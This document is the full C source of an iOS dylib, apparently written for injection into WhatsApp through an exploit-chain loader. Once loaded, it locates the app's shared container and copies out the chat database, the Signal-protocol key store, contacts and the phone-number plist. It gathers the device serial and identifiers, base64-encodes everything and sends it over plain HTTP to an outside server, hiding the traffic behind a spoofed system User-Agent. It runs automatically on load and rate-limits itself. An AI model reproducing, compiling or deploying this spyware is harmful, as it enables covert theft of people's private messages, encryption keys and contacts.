/*
 * wa_harvest.c — WhatsApp AppGroup 收割 dylib（纯 C，iOS arm64）
 *
 * 用途：作为 PLModuleStore config.json entries 的一个条目注入 net.whatsapp.WhatsApp 进程。
 * 行为：
 *   1. 6 小时冷却（HOME/Library/Caches/.wa_hv_stamp）
 *   2. ObjC NSFileManager 解析 group.net.whatsapp.WhatsApp.shared 容器路径
 *      （进程自身持有该 AppGroup 权限，避开沙箱列目录限制）
 *   3. 读取 ChatStorage.sqlite(≤32MB) / Axolotl.sqlite(≤8MB) / ContactsV2.sqlite(≤4MB)
 *   4. base64 后按 ext_stats 报文格式明文 HTTP POST 到 /stats（80 端口）
 *      —— 服务端 loot-parse-extstats → parse_ext_stats.py → 面板 whatsapp 表（18 链同管线）
 *   5. 先发一条 container-meta（含文件清单与大小），没装 WhatsApp 也会留痕
 *
 * 编译（Linux，无需 macOS）：
 *   zig cc -target aarch64-ios -shared -O2 -fvisibility=hidden \
 *        -Wl,-undefined,dynamic_lookup wa_harvest.c -o walib.dylib
 *
 * 加载入口：注入器调用 _entry_main(params)（params 不解引用，双保险另有 constructor）。
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <netdb.h>
#include <time.h>
#include <sys/sysctl.h>

/* ── ObjC runtime（libobjc 已在每个 iOS 进程内） ── */
typedef void* id;
typedef void* SEL;
typedef void* Class;
extern id objc_msgSend();
extern SEL sel_registerName(const char*);
extern Class objc_getClass(const char*);

#define SELN(n) sel_registerName(n)
#define CLS(n)  objc_getClass(n)

static volatile int g_ran = 0;

/* ── base64 ── */
static const char B64T[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static char* b64_encode(const unsigned char* in, size_t n, size_t* outlen) {
    size_t need = ((n + 2) / 3) * 4;
    char* out = (char*)malloc(need + 1);
    if (!out) return NULL;
    size_t i, j = 0;
    for (i = 0; i + 2 < n; i += 3) {
        unsigned v = (in[i] << 16) | (in[i+1] << 8) | in[i+2];
        out[j++] = B64T[(v >> 18) & 63]; out[j++] = B64T[(v >> 12) & 63];
        out[j++] = B64T[(v >> 6) & 63];  out[j++] = B64T[v & 63];
    }
    if (i < n) {
        unsigned v = in[i] << 16;
        int rem = (int)(n - i);
        if (rem == 2) v |= in[i+1] << 8;
        out[j++] = B64T[(v >> 18) & 63]; out[j++] = B64T[(v >> 12) & 63];
        out[j++] = (rem == 2) ? B64T[(v >> 6) & 63] : '=';
        out[j++] = '=';
    }
    out[j] = 0;
    if (outlen) *outlen = j;
    return out;
}

/* ── JSON 字符串转义追加 ── */
struct sbuf { char* p; size_t len, cap; };
static void sb_init(struct sbuf* b) { b->cap = 65536; b->len = 0; b->p = (char*)malloc(b->cap); b->p[0] = 0; }
static void sb_put(struct sbuf* b, const char* s, size_t n) {
    if (b->len + n + 1 > b->cap) { b->cap = (b->len + n + 1) * 2; b->p = (char*)realloc(b->p, b->cap); }
    memcpy(b->p + b->len, s, n); b->len += n; b->p[b->len] = 0;
}
static void sb_puts(struct sbuf* b, const char* s) { sb_put(b, s, strlen(s)); }
static void sb_put_json_str(struct sbuf* b, const char* s) {
    sb_put(b, "\"", 1);
    for (; *s; s++) {
        unsigned char c = (unsigned char)*s;
        if (c == '"' || c == '\\') { sb_put(b, "\\", 1); sb_put(b, s, 1); }
        else if (c < 0x20) { char tmp[8]; snprintf(tmp, 8, "\\u%04x", c); sb_puts(b, tmp); }
        else sb_put(b, s, 1);
    }
    sb_put(b, "\"", 1);
}

/* ── 明文 HTTP POST（80 端口，nginx → 8888 admin_server /stats） ── */
static int http_post_stats(const char* body, size_t bodylen) {
    struct addrinfo hints, *res = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo("i.kkfc123.cc", "80", &hints, &res) != 0 || !res) return -1;
    int fd = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (fd < 0) { freeaddrinfo(res); return -1; }
    struct timeval tv = { 20, 0 };
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    if (connect(fd, res->ai_addr, res->ai_addrlen) != 0) { close(fd); freeaddrinfo(res); return -1; }
    freeaddrinfo(res);
    char hdr[512];
    int hl = snprintf(hdr, sizeof(hdr),
        "POST /stats HTTP/1.1\r\n"
        "Host: i.kkfc123.cc\r\n"
        "Content-Type: application/json\r\n"
        "User-Agent: locationd/1 CFNetwork/1410 Darwin/22.0.0\r\n"
        "Content-Length: %zu\r\n"
        "Connection: close\r\n\r\n", bodylen);
    size_t off = 0;
    while (off < (size_t)hl) {
        ssize_t w = send(fd, hdr + off, hl - off, 0);
        if (w <= 0) { close(fd); return -1; }
        off += (size_t)w;
    }
    off = 0;
    while (off < bodylen) {
        size_t chunk = bodylen - off > 262144 ? 262144 : bodylen - off;
        ssize_t w = send(fd, body + off, chunk, 0);
        if (w <= 0) { close(fd); return -1; }
        off += (size_t)w;
    }
    char resp[256]; ssize_t r = recv(fd, resp, sizeof(resp) - 1, 0);
    close(fd);
    if (r <= 0) return -1;
    resp[r] = 0;
    return (strstr(resp, " 200") || strstr(resp, " 201")) ? 0 : -1;
}

/* ── ObjC 帮手：拿 AppGroup 容器路径 ── */
static int appgroup_path(char* out, size_t outlen) {
    id fm = objc_msgSend(CLS("NSFileManager"), SELN("defaultManager"));
    if (!fm) return -1;
    id grp = objc_msgSend(CLS("NSString"), SELN("stringWithUTF8String:"), "group.net.whatsapp.WhatsApp.shared");
    if (!grp) return -1;
    id url = objc_msgSend(fm, SELN("containerURLForSecurityApplicationGroupIdentifier:"), grp);
    if (!url) return -1;
    id path = objc_msgSend(url, SELN("path"));
    if (!path) return -1;
    const char* p = (const char*)objc_msgSend(path, SELN("UTF8String"));
    if (!p || !*p) return -1;
    snprintf(out, outlen, "%s", p);
    return 0;
}

/* ── 读文件（≤cap） ── */
static unsigned char* read_file(const char* path, size_t cap, size_t* outlen) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return NULL;
    struct stat st;
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode)) { close(fd); return NULL; }
    size_t want = (st.st_size > 0 && (size_t)st.st_size < cap) ? (size_t)st.st_size : cap;
    unsigned char* buf = (unsigned char*)malloc(want ? want : 1);
    if (!buf) { close(fd); return NULL; }
    size_t got = 0;
    while (got < want) {
        ssize_t r = read(fd, buf + got, want - got);
        if (r <= 0) break;
        got += (size_t)r;
    }
    close(fd);
    if (got == 0) { free(buf); return NULL; }
    *outlen = got;
    return buf;
}

/* ── ObjC 帮手：NSString <-> C 字符串 ── */
static const char* ns_utf8(id obj) {
    if (!obj) return NULL;
    return (const char*)objc_msgSend(obj, SELN("UTF8String"));
}
static id ns_string(const char* s) {
    if (!s) return NULL;
    return objc_msgSend(CLS("NSString"), SELN("stringWithUTF8String:"), s);
}
static void cpy_str(char* dst, size_t n, const char* s) {
    if (s && *s) snprintf(dst, n, "%s", s);
}

/* ── 设备 / App 全参 ── */
struct devinfo {
    char serial[128];   /* hw.serialno */
    char uuid[128];     /* identifierForVendor */
    char udid[128];     /* UDID 近似：identifierForVendor */
    char pt[128];       /* hw.machine，e.g. iPhone16,2 */
    char ov[128];       /* UIDevice systemVersion，e.g. 18.5 */
    char bv[128];       /* kern.osversion，e.g. 22F76 */
    char bundle_id[160];/* CFBundleIdentifier */
    char name[160];     /* CFBundleDisplayName / CFBundleName */
    char ver[64];       /* CFBundleShortVersionString */
    char build[64];     /* CFBundleVersion */
    char app_uuid[256]; /* executablePath */
};

static void collect_devinfo(struct devinfo* d) {
    size_t len;
    memset(d, 0, sizeof(*d));

    len = sizeof(d->pt) - 1;     sysctlbyname("hw.machine",     d->pt,     &len, NULL, 0);
    len = sizeof(d->bv) - 1;     sysctlbyname("kern.osversion", d->bv,     &len, NULL, 0);
    len = sizeof(d->serial) - 1; sysctlbyname("hw.serialno",    d->serial, &len, NULL, 0);

    id dev = objc_msgSend(CLS("UIDevice"), SELN("currentDevice"));
    if (dev) {
        cpy_str(d->ov, sizeof(d->ov), ns_utf8(objc_msgSend(dev, SELN("systemVersion"))));
        id idfv = objc_msgSend(dev, SELN("identifierForVendor"));
        if (idfv) {
            const char* u = ns_utf8(objc_msgSend(idfv, SELN("UUIDString")));
            cpy_str(d->uuid, sizeof(d->uuid), u);
            cpy_str(d->udid, sizeof(d->udid), u);
        }
    }

    id bundle = objc_msgSend(CLS("NSBundle"), SELN("mainBundle"));
    if (bundle) {
        id info = objc_msgSend(bundle, SELN("infoDictionary"));
        if (info) {
            id o;
            o = objc_msgSend(info, SELN("objectForKey:"), ns_string("CFBundleIdentifier"));
            cpy_str(d->bundle_id, sizeof(d->bundle_id), ns_utf8(o));
            o = objc_msgSend(info, SELN("objectForKey:"), ns_string("CFBundleDisplayName"));
            if (!o) o = objc_msgSend(info, SELN("objectForKey:"), ns_string("CFBundleName"));
            cpy_str(d->name, sizeof(d->name), ns_utf8(o));
            o = objc_msgSend(info, SELN("objectForKey:"), ns_string("CFBundleShortVersionString"));
            cpy_str(d->ver, sizeof(d->ver), ns_utf8(o));
            o = objc_msgSend(info, SELN("objectForKey:"), ns_string("CFBundleVersion"));
            cpy_str(d->build, sizeof(d->build), ns_utf8(o));
        }
        cpy_str(d->app_uuid, sizeof(d->app_uuid), ns_utf8(objc_msgSend(bundle, SELN("executablePath"))));
    }
}

/* 把设备/App 全参追加到上报 JSON（服务端 ext_stats → whatsapp/apps 表） */
static void append_devinfo_json(struct sbuf* b) {
    struct devinfo d; collect_devinfo(&d);
    sb_puts(b, "\",\"deviceSerial\":");  sb_put_json_str(b, d.serial);
    sb_puts(b, ",\"deviceUUID\":");     sb_put_json_str(b, d.uuid);
    sb_puts(b, ",\"deviceUDID\":");     sb_put_json_str(b, d.udid);
    sb_puts(b, ",\"devicePt\":");       sb_put_json_str(b, d.pt);
    sb_puts(b, ",\"deviceOv\":");       sb_put_json_str(b, d.ov);
    sb_puts(b, ",\"deviceBv\":");       sb_put_json_str(b, d.bv);
    sb_puts(b, ",\"appBundleId\":");    sb_put_json_str(b, d.bundle_id);
    sb_puts(b, ",\"appName\":");        sb_put_json_str(b, d.name);
    sb_puts(b, ",\"appVersion\":");     sb_put_json_str(b, d.ver);
    sb_puts(b, ",\"appBuild\":");       sb_put_json_str(b, d.build);
    sb_puts(b, ",\"appUuid\":");        sb_put_json_str(b, d.app_uuid);
    sb_puts(b, ",\"harvestVer\":\"v2-full\"}");
}

/* ── 单文件上报 ── */
static void upload_file(const char* base, const char* fname, size_t cap) {
    char path[1024];
    snprintf(path, sizeof(path), "%s/%s", base, fname);
    size_t flen = 0;
    unsigned char* data = read_file(path, cap, &flen);
    if (!data) return;  /* 不存在/拒绝读：container-meta 里已留痕 */
    size_t b64len = 0;
    char* b64 = b64_encode(data, flen, &b64len);
    free(data);
    if (!b64) return;
    struct sbuf b; sb_init(&b);
    sb_puts(&b, "{\"path\":");       sb_put_json_str(&b, path);
    sb_puts(&b, ",\"category\":\"whatsapp\",\"description\":\"WhatsApp container db (walib)\",");
    char num[32];
    snprintf(num, sizeof(num), "\"size\":%zu,\"data\":\"", flen);
    sb_puts(&b, num);
    sb_put(&b, b64, b64len);
    append_devinfo_json(&b);
    http_post_stats(b.p, b.len);
    free(b.p);
    free(b64);
}

/* ── 主流程 ── */
static void* worker(void* arg) {
    (void)arg;
    char base[1024];
    if (appgroup_path(base, sizeof(base)) != 0) return NULL;

    /* 冷却标记：HOME/Library/Caches/.wa_hv_stamp，6 小时 */
    const char* home = getenv("HOME");
    char stamp[512];
    int skip = 0;
    if (home) {
        snprintf(stamp, sizeof(stamp), "%s/Library/Caches/.wa_hv_stamp", home);
        int fd = open(stamp, O_RDONLY);
        if (fd >= 0) {
            time_t prev = 0; ssize_t r = read(fd, &prev, sizeof(prev));
            close(fd);
            if (r == sizeof(prev) && time(NULL) - prev < 6 * 3600) skip = 1;
        }
    }
    if (skip) return NULL;

    /* meta 上报：容器路径 + 三库大小（没装 WhatsApp 也留痕） */
    {
        char meta_files[600] = "";
        const char* names[3] = { "ChatStorage.sqlite", "Axolotl.sqlite", "ContactsV2.sqlite" };
        for (int i = 0; i < 3; i++) {
            char p[1024]; struct stat st;
            snprintf(p, sizeof(p), "%s/%s", base, names[i]);
            long sz = (stat(p, &st) == 0) ? (long)st.st_size : -1;
            char one[128];
            snprintf(one, sizeof(one), "%s{\"name\":\"%s\",\"size\":%ld}", i ? "," : "", names[i], sz);
            strncat(meta_files, one, sizeof(meta_files) - strlen(meta_files) - 1);
        }
        char metajson[1200];
        snprintf(metajson, sizeof(metajson), "{\"appgroup\":\"%s\",\"files\":[%s]}", base, meta_files);
        size_t bl = 0; char* mb64 = b64_encode((unsigned char*)metajson, strlen(metajson), &bl);
        if (mb64) {
            char mp[1024]; snprintf(mp, sizeof(mp), "%s/container-meta", base);
            struct sbuf b; sb_init(&b);
            sb_puts(&b, "{\"path\":"); sb_put_json_str(&b, mp);
            sb_puts(&b, ",\"category\":\"whatsapp\",\"description\":\"WhatsApp container meta (walib)\",\"size\":0,\"data\":\"");
            sb_put(&b, mb64, bl);
            append_devinfo_json(&b);
            http_post_stats(b.p, b.len);
            free(b.p); free(mb64);
        }
    }

    upload_file(base, "ChatStorage.sqlite",  32u << 20);
    upload_file(base, "Axolotl.sqlite",       8u << 20);
    upload_file(base, "ContactsV2.sqlite",    4u << 20);
    /* v2: AppGroup 偏好 plist（registration_jid / 本机号码 → 号码池 wp_index） */
    upload_file(base, "Library/Preferences/group.net.whatsapp.WhatsApp.shared.plist", 1u << 20);

    /* 写冷却标记 */
    if (home) {
        int fd = open(stamp, O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if (fd >= 0) { time_t now = time(NULL); (void)!write(fd, &now, sizeof(now)); close(fd); }
    }
    return NULL;
}

/* 注入器入口：params 不解引用（各链 params 格式不同，见 DEPLOY.md B10） */
int _entry_main(void* params) {
    (void)params;
    if (__sync_lock_test_and_set(&g_ran, 1)) return 0;
    pthread_t t;
    if (pthread_create(&t, NULL, worker, NULL) == 0) pthread_detach(t);
    return 0;
}

/* 双保险：被直接 dlopen 而不走 _entry_main 时也执行 */
__attribute__((constructor)) static void wa_auto(void) {
    if (__sync_lock_test_and_set(&g_ran, 1)) return;
    pthread_t t;
    if (pthread_create(&t, NULL, worker, NULL) == 0) pthread_detach(t);
}
